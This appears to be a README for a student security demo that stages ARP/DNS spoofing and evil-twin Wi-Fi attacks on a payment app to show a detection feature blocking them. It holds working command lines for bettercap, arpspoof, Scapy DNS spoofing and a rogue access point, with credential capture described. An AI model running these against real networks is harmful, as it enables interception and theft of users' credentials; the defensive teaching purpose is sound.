# AegisPay Attack Lab

Three attack vectors are provided. Pick the one that matches your hardware
and your demo narrative.

## Vector 1: ARP + DNS Spoofing (NO extra hardware needed)

**Recommended for the academic demo.** Works on any laptop with a working
WiFi card, attacker and victim on the same WiFi.

### Setup (Kali VM)
```bash
sudo apt update
sudo apt install -y bettercap
chmod +x arp_spoof.sh
```

### Find target IP (your phone or your Windows host)
```bash
# From Kali, scan the local network
sudo nmap -sn 192.168.1.0/24
```

### Launch attack
```bash
sudo ./arp_spoof.sh <target_ip> wlan0
```

### What happens
- Bettercap poisons the ARP cache of target and gateway, MITM established
- DNS queries for `aegispay.local` are answered with the attacker's IP
- Network traffic from target is logged and matched against credential regex
- AegisPay v1 has no idea, AegisPay v2 detects ARP + DNS anomalies and blocks

---

## Vector 2: Pure DNS Spoofing (Scapy, educational)

If bettercap is too heavy or unavailable. Smaller scope but more transparent
about what is happening — useful for explaining the technique to the assessor.

```bash
sudo pip3 install scapy
sudo python3 dns_spoof.py --iface wlan0 --redirect-to 10.0.0.1
```

This only spoofs DNS replies. Pair with manual ARP poisoning if needed:
```bash
sudo arpspoof -i wlan0 -t <target_ip> <gateway_ip>
```

---

## Vector 3: Evil Twin Access Point (requires AR9271 USB adapter)

Most dramatic, but requires Atheros AR9271 (or compatible) USB WiFi adapter
that supports AP mode. ~$25 AUD on eBay.

### Setup
```bash
sudo apt install -y hostapd dnsmasq
chmod +x evil_twin.sh
```

### Launch
```bash
sudo ./evil_twin.sh wlan1 "Free_Cafe_WiFi"
```

Plug the adapter, find its name with `ip link show` (typically `wlan1`).
Your phone will see "Free_Cafe_WiFi" as an open network. Connect to it →
all traffic is now under your control.

---

## Defence Verification (run on the AegisPay host)

Before running any attack, confirm AegisPay v2 is running with PROTECTION_MODE=on:

```bash
# Windows (host)
set PROTECTION_MODE=on
python app/app.py
```

Open the app at http://<host_ip>:5000 from your phone. You should see
the **Network Trust Score** widget polling every 5 seconds. When the
attack starts, the widget should drop to red within ~5 seconds and any
attempted transaction will be blocked.

To toggle to vulnerable v1 (for the "before" half of the demo):
```bash
set PROTECTION_MODE=off
python app/app.py
```

---

## Demo Cheatsheet (5-minute presentation)

| Time  | Action |
|-------|--------|
| 0:00  | Show the threat: `$2.18B` lost to scams in Australia 2025 |
| 0:30  | Open AegisPay v1 on phone (vulnerable). Connect to demo WiFi. |
| 1:00  | In Kali: `sudo ./arp_spoof.sh <phone_ip>` — attack starts |
| 1:30  | On phone: log in, attempt $500 transfer → succeeds. Show captured creds in Kali terminal. |
| 2:30  | Stop the v1 server. Restart with `PROTECTION_MODE=on`. Don't stop the attack. |
| 3:00  | Reload AegisPay on phone → Trust Score drops to red instantly |
| 3:15  | Attempt same transfer → BLOCKED screen appears |
| 3:45  | Show the alerts log — attack was logged with all signal evidence |
| 4:15  | Walk through architecture diagram briefly |
| 4:30  | Business impact + Scams Prevention Framework alignment |
| 5:00  | Done. |
